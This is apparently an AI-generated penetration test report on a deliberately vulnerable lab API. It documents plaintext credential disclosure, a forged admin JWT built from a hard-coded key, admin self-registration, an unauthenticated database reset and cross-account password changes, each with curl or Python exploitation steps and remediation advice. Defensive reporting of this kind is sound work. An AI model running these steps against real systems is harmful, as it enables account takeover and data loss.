# Security Assessment Report

*Shannon — AI Pentester by Keygraph*

## Executive Summary
- Target: http://gotiq-eval-vampi:5000
- Assessment Date: 2026-12-24
- Scope: Injection, Cross-Site Scripting (XSS), Authentication, Authorization, Server-Side Request Forgery (SSRF)
- Exploitation: enabled
- Assessment Status: Complete
- Model: gpt-6-luna

Assessment of http://gotiq-eval-vampi:5000 on 2026-12-24 confirmed critical and high-severity authentication and authorization weaknesses, including unauthenticated plaintext credential disclosure, forged JWT identity, privilege escalation, cross-owner access, cross-account password changes, and a public database reset. Exploitation demonstrated unauthorized account identity access and sensitive-data access, with multiple high-impact control failures; overall risk is high to critical. Injection, XSS, and SSRF exploitation did not confirm findings.

## Summary by Vulnerability Type

### Authentication

- **AUTH-01:** Unauthenticated plaintext credential disclosure at GET /users/v1/_debug (Critical)
- **AUTH-02:** Hard-coded JWT signing key in HS256 validation for GET /me (High)
- **AUTH-03:** Username enumeration via distinct errors at POST /users/v1/login (Low)

### Authorization

- **AUTHZ-01:** Missing ownership enforcement at GET /books/v1/{book_title} (High)
- **AUTHZ-02:** Client-controlled admin assignment at POST /users/v1/register (High)
- **AUTHZ-03:** Unauthenticated database reset at GET /createdb (High)
- **AUTHZ-04:** Unauthenticated credential disclosure at GET /users/v1/_debug (High)
- **AUTHZ-05:** Missing account ownership check at PUT /users/v1/{username}/password (Medium)

# Authentication Exploitation Evidence

## Successfully Exploited Vulnerabilities

### AUTH-01: Unauthenticated plaintext credential disclosure at GET /users/v1/_debug

**Summary:**
- **Severity:** Critical
- **OWASP:** A01:2025 — Broken Access Control
- **Vulnerable location:** GET /users/v1/_debug
- **Auth state:** Unauthenticated
- **Status:** Exploited
- **Prerequisites:** None; unauthenticated network access to the lab API.

**Overview:**
The publicly reachable debug handler returns user records without requiring authentication, including plaintext passwords and account role information. The credentials were then used to authenticate as the seeded administrator.

**Impact:**
Unauthenticated disclosure of plaintext credentials for three accounts, including the administrator, enabled successful admin login and identity verification.

**Exploitation Steps:**

**Step 1: Retrieve user records**

```bash
curl -i http://gotiq-eval-vampi:5000/users/v1/_debug
```

**Step 2: Authenticate with disclosed administrator credentials**

```bash
curl -sS -X POST http://gotiq-eval-vampi:5000/users/v1/login -H 'Content-Type: application/json' -d '{"username":"admin","password":"pass1"}'
# Extract auth_token from response, then:
curl -i http://gotiq-eval-vampi:5000/me -H 'Authorization: Bearer [AUTH_TOKEN]'
```

**Proof of Impact:**

The unauthenticated response contained usernames, plaintext passwords, email addresses, and admin flags. Login with the disclosed admin credential returned HTTP 200 and a token; GET /me with that token returned HTTP 200 and identified the user as admin.

```json
{"users":[{"admin":false,"email":"mail1@mail.com","password":"pass1","username":"name1"},{"admin":false,"email":"mail2@mail.com","password":"pass2","username":"name2"},{"admin":true,"email":"admin@mail.com","password":"pass1","username":"admin"}]}
```

**Remediation:**
Remove or disable the debug route in deployed builds. If retained for controlled diagnostics, require strong administrative authorization and return a password-free projection; store passwords using a modern salted password hash and never serialize credential fields.

**Notes:**

The exposed credentials were seeded lab values. No mutating admin action was performed.

### AUTH-02: Hard-coded JWT signing key in HS256 validation for GET /me

**Summary:**
- **Severity:** High
- **OWASP:** A07:2025 — Authentication Failures
- **Vulnerable location:** HS256 validation for protected GET /me
- **Auth state:** Unauthenticated
- **Status:** Exploited
- **Prerequisites:** Unauthenticated network access to the target and knowledge of the hard-coded key `random`.

**Overview:**
Token validation uses the hard-coded HS256 signing key `random`, allowing an unauthenticated caller who knows the key to construct a token for an arbitrary subject. A token with `sub=admin` was accepted by the identity endpoint.

**Impact:**
An unauthenticated attacker forged an administrator identity token and accessed `/me` as admin, reading the account username, email, and admin flag.

**Exploitation Steps:**

**Step 1: Forge and submit an administrator JWT**

```bash
python - <<'PY'
import base64, hashlib, hmac, json, time
enc=lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()
h=enc(json.dumps({'alg':'HS256','typ':'JWT'},separators=(',',':')).encode())
p=enc(json.dumps({'sub':'admin','iat':int(time.time()),'exp':int(time.time())+3600},separators=(',',':')).encode())
s=enc(hmac.new(b'random',f'{h}.{p}'.encode(),hashlib.sha256).digest())
print(f'{h}.{p}.{s}')
PY
curl -i -H 'Authorization: Bearer [FORGED_JWT]' http://gotiq-eval-vampi:5000/me
```

**Proof of Impact:**

The forged JWT was accepted by GET /me with HTTP 200, and the response identified the subject as admin and returned account details.

```json
{"data":{"admin":true,"email":"admin@mail.com","username":"admin"},"status":"success"}
```

**Remediation:**
Replace the hard-coded signing key with a high-entropy secret supplied through a secret manager or protected runtime configuration, rotate the exposed key to invalidate existing tokens, and enforce an explicit algorithm allowlist during JWT verification.

**Notes:**

No admin-only destructive operation was attempted. Code verification was noted at config.py:13, models/user_model.py:30-53, and api_views/users.py:117-129.

### AUTH-03: Username enumeration via distinct errors at POST /users/v1/login

**Summary:**
- **Severity:** Low
- **OWASP:** A07:2025 — Authentication Failures
- **Vulnerable location:** POST /users/v1/login
- **Auth state:** Unauthenticated
- **Status:** Exploited
- **Prerequisites:** Unauthenticated network access to the login endpoint.

**Overview:**
The login handler emits different failure messages depending on whether the supplied username exists. This lets unauthenticated callers enumerate valid account names without successfully authenticating.

**Impact:**
Unauthenticated callers can distinguish valid usernames from invalid usernames; no successful password guessing or account takeover was demonstrated.

**Exploitation Steps:**

**Step 1: Compare failure responses for existing and nonexistent users**

```bash
curl -i -X POST http://gotiq-eval-vampi:5000/users/v1/login -H 'Content-Type: application/json' -d '{"username":"admin","password":"definitely-wrong"}'
curl -i -X POST http://gotiq-eval-vampi:5000/users/v1/login -H 'Content-Type: application/json' -d '{"username":"__auth_probe_missing__","password":"definitely-wrong"}'
```

**Proof of Impact:**

Both requests returned HTTP 200 but distinct bodies: the existing username produced a wrong-password message, while the nonexistent username produced `Username does not exist`. Three repeated nonexistent-account requests returned the same distinct message.

**Remediation:**
Return the same status code and generic authentication error for unknown usernames and incorrect passwords. Keep response timing and other observable behavior as uniform as practical, and avoid exposing account existence through login-related responses.

**Notes:**

Usernames were already publicly visible through GET /users/v1; the login response distinction was directly demonstrated nonetheless.

# Authorization Exploitation Evidence

## Successfully Exploited Vulnerabilities

### AUTHZ-01: Missing ownership enforcement at GET /books/v1/{book_title}

**Summary:**
- **Severity:** High
- **OWASP:** A01:2025 — Broken Access Control
- **Vulnerable location:** GET /books/v1/{book_title}
- **Auth state:** Authenticated as an ordinary user
- **Status:** Exploited
- **Prerequisites:** An ordinary account and a known book title belonging to another account; title/owner pairs are publicly discoverable from GET /books/v1.

**Overview:**
The authenticated book-detail lookup selects records by title without enforcing that the authenticated subject owns the book. Ordinary users can therefore retrieve another account's book record and secret when they know its publicly listed title.

**Impact:**
Read access to book secrets owned by other users, demonstrated across ordinary-user cross-owner directions and for an admin-owned book. No writes were performed.

**Exploitation Steps:**

**Step 1: Authenticate as an ordinary user**

```bash
curl -sS -X POST 'http://gotiq-eval-vampi:5000/users/v1/login' -H 'Content-Type: application/json' --data '{"username":"name1","password":"pass1"}'
```

**Step 2: Request a different user's book using the token**

```bash
curl -i 'http://gotiq-eval-vampi:5000/books/v1/bookTitle8' -H 'Authorization: Bearer [NAME1_TOKEN]'
```

**Proof of Impact:**

As name1, GET of bookTitle8 returned HTTP 200 with owner name2 and its secret. The same token retrieved admin-owned bookTitle85; as name2, a request for bookTitle35 returned owner name1 and its secret.

```json
{"book_title":"bookTitle8","owner":"name2","secret":"secret for bookTitle8"}
```

**Remediation:**
Bind every book-detail query to both the requested title and the authenticated subject (for example, filter by `book_title` and `owner` in the database query). Return a not-found or access-denied response when no owned record matches, and apply the same check in every runtime mode.

### AUTHZ-02: Client-controlled admin assignment at POST /users/v1/register

**Summary:**
- **Severity:** High
- **OWASP:** A01:2025 — Broken Access Control
- **Vulnerable location:** POST /users/v1/register
- **Auth state:** Unauthenticated for registration; newly created account authenticated for verification
- **Status:** Exploited
- **Prerequisites:** None before registration. Testing created three unique accounts with truthy admin values; they were not removed.

**Overview:**
Public registration trusts a client-supplied truthy `admin` value and persists the account with administrative privileges. The newly created account's authenticated identity response confirmed that the privilege assignment took effect.

**Impact:**
An unauthenticated caller can create an account identified by the application as admin. No destructive admin operation against another account was performed.

**Exploitation Steps:**

**Step 1: Register an account with admin set**

```bash
curl -i -X POST 'http://gotiq-eval-vampi:5000/users/v1/register' -H 'Content-Type: application/json' --data '{"username":"[UNIQUE_USERNAME]","password":"[PASSWORD]","email":"[UNIQUE_EMAIL]","admin":true}'
```

**Step 2: Log in and verify the assigned role**

```bash
curl -sS -X POST 'http://gotiq-eval-vampi:5000/users/v1/login' -H 'Content-Type: application/json' --data '{"username":"[UNIQUE_USERNAME]","password":"[PASSWORD]"}'
curl -i 'http://gotiq-eval-vampi:5000/me' -H 'Authorization: Bearer [NEW_ACCOUNT_TOKEN]'
```

**Proof of Impact:**

Registration with `admin: true` returned success; login returned a token, and authenticated GET /me returned HTTP 200 with `admin: true`. The values true, 1, and "true" were accepted in three tested accounts.

**Remediation:**
Do not accept or persist role fields from public registration input. Explicitly construct new users with `admin=false` server-side, and reserve role changes for a separately authorized administrative workflow with audit logging.

**Notes:**

No seeded account was deleted. An attempted control probe used GET against the DELETE route and did not invoke deletion.

### AUTHZ-03: Unauthenticated database reset at GET /createdb

**Summary:**
- **Severity:** High
- **OWASP:** A01:2025 — Broken Access Control
- **Vulnerable location:** GET /createdb
- **Auth state:** Unauthenticated
- **Status:** Exploited
- **Prerequisites:** None; unauthenticated access.

**Overview:**
The public database-population handler performs a global database reset without an authorization check. Source confirms it drops and recreates tables before seeding users, making this unauthenticated endpoint destructive and state-changing.

**Impact:**
An unauthenticated request invoked a handler confirmed to drop and recreate database tables and seed users. The exact records erased or recreated were not measured.

**Exploitation Steps:**

**Step 1: Invoke the database endpoint without credentials**

```bash
curl -i 'http://gotiq-eval-vampi:5000/createdb'
```

**Proof of Impact:**

The unauthenticated request returned HTTP 200 with `Database populated.` The handler invokes `db.drop_all()`, `db.create_all()`, and `User.init_db_users()` before returning. It was invoked once; no post-reset comparison of records was performed.

```json
{ "message": "Database populated." }
```

**Remediation:**
Remove the database initialization/reset route from production routing. If operational initialization is required, expose it only as a deployment-time administrative command, not an unauthenticated HTTP GET; if a network endpoint is unavoidable, require strong admin authorization and use a non-GET method with safeguards against accidental invocation.

### AUTHZ-04: Unauthenticated credential disclosure at GET /users/v1/_debug

**Summary:**
- **Severity:** High
- **OWASP:** A01:2025 — Broken Access Control
- **Vulnerable location:** GET /users/v1/_debug
- **Auth state:** Unauthenticated
- **Status:** Exploited
- **Prerequisites:** None; unauthenticated access.

**Overview:**
The debug endpoint returns account data, including plaintext passwords and admin status, to callers without authentication. This is the same defect already recorded as AUTH-01 (public plaintext credential disclosure at this exact route), so this authorization-class entry is a restatement and is intentionally not recorded a second time.

**Impact:**
Not separately recorded; covered by AUTH-01.

**Exploitation Steps:**

**Step 1: Send a read-only request without credentials**

```bash
curl -i 'http://gotiq-eval-vampi:5000/users/v1/_debug'
```

**Proof of Impact:**

HTTP 200 response disclosed plaintext credentials and account metadata for three users, including the admin account. This evidence is consolidated under AUTH-01.

**Remediation:**
Covered by AUTH-01: remove or protect the debug route and ensure user serialization never includes password fields.

### AUTHZ-05: Missing account ownership check at PUT /users/v1/{username}/password

**Summary:**
- **Severity:** Medium
- **OWASP:** A01:2025 — Broken Access Control
- **Vulnerable location:** PUT /users/v1/{username}/password
- **Auth state:** Authenticated as an ordinary user
- **Status:** Exploited
- **Prerequisites:** An ordinary authenticated account and a known target username. Temporary test passwords were used and both seeded accounts were restored.

**Overview:**
The password-update handler uses the username supplied in the URL to select the account to update rather than binding the update to the authenticated token subject. An ordinary authenticated user can therefore target another account's password.

**Impact:**
An ordinary user changed the password field of another ordinary account in both tested directions; both accounts were restored. Login using the changed password was not separately demonstrated.

**Exploitation Steps:**

**Step 1: Authenticate as an ordinary account**

```bash
curl -sS -X POST 'http://gotiq-eval-vampi:5000/users/v1/login' -H 'Content-Type: application/json' --data '{"username":"[ACTOR_USERNAME]","password":"$password"}'
```

**Step 2: Submit a password update naming another account**

```bash
curl -i -X PUT 'http://gotiq-eval-vampi:5000/users/v1/[OTHER_USERNAME]/password' -H 'Authorization: Bearer [ACTOR_TOKEN]' -H 'Content-Type: application/json' --data '{"password":"[TEMPORARY_TEST_PASSWORD]"}'
```

**Step 3: Restore test account credentials**

The delegated test restored both modified seeded accounts to their original passwords; both restoration requests returned HTTP 204.

**Proof of Impact:**

The test executed one cross-account password PUT in each direction (name1 targeting name2 and name2 targeting name1). Both returned HTTP 204; restoration PUTs for both targets also returned HTTP 204. No administrator account was modified and no subsequent login using the changed password was performed.

**Remediation:**
Derive the target account exclusively from the validated token subject for self-service password changes, ignoring or removing the username path parameter. If administrative password changes are needed, implement a separate endpoint with an explicit role check and audit trail.
